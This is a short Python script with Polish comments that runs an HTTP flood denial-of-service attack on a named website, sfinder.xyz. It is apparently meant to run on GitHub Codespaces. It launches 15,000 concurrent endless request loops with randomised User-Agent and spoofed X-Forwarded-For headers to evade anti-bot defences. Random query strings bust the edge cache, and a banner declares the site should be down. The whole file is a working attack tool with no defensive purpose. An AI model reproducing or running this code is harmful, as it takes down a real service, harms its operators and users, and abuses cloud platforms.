import asyncio
import aiohttp
import random

TARGET = "https://www.sfinder.xyz/"
# Na Codespaces ustawiamy 15 000 połączeń - to jest siła ognia Azure
CONCURRENT_LIMIT = 15000 

async def titan_pulse(session):
    while True:
        try:
            # Używamy unikalnych nagłówków, by oszukać systemy anty-botowe
            headers = {
                "User-Agent": f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) {random.getrandbits(32)}",
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Cache-Control": "no-cache",
                "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            }
            # Unikalny URL niszczy cache na krawędzi sieci (Edge)
            url = f"{TARGET}?t={random.getrandbits(64)}"
            
            async with session.get(url, headers=headers, timeout=0.2) as response:
                await response.release()
        except:
            pass

async def main():
    print("--- PROTOKÓŁ TITAN: URUCHOMIONO NA GITHUB CODESPACES ---")
    conn = aiohttp.TCPConnector(limit=CONCURRENT_LIMIT, ssl=False)
    async with aiohttp.ClientSession(connector=conn) as session:
        tasks = [asyncio.create_task(titan_pulse(session)) for _ in range(CONCURRENT_LIMIT)]
        while True:
            await asyncio.sleep(1)
            print("[!!!] SFINDER.XYZ POWINIEN BYĆ NIEOBECNY [!!!]")

if __name__ == "__main__":
    asyncio.run(main())
